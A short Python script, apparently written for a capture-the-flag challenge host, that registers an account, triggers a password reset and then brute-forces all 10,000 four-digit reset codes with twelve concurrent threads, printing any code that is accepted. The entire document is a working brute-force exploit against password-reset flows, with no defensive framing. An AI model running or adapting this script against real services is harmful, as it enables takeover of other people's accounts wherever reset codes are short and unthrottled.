import httpx, concurrent.futures, time

T = "http://80-ebf9af88-e824-459d-89c7-b5b4757bdcb8.challenge.ctfplus.cn"
email, pw = "probeC@account.local", "Passw0rd!23"

def session():
    s = httpx.Client(timeout=10, trust_env=False)
    s.post(f"{T}/register", data={"email": email, "password": pw})
    s.post(f"{T}/login", data={"email": email, "password": pw})
    s.post(f"{T}/forgot", data={"email": email})
    return s

session()  # trigger a fresh code
t0 = time.time()
found = []

def attempt(code):
    if found:
        return
    try:
        s = httpx.Client(timeout=10, trust_env=False)
        r = s.post(f"{T}/reset", data={"email": email, "code": code, "password": "Zz123456!"})
        if r.status_code != 400:
            found.append((code, r.status_code, r.text[:100]))
            print("HIT", code, r.status_code, r.text[:100], flush=True)
    except Exception:
        pass

with concurrent.futures.ThreadPoolExecutor(max_workers=12) as pool:
    list(pool.map(attempt, [f"{i:04d}" for i in range(10000)]))
print("elapsed", round(time.time()-t0,1), "found", found)
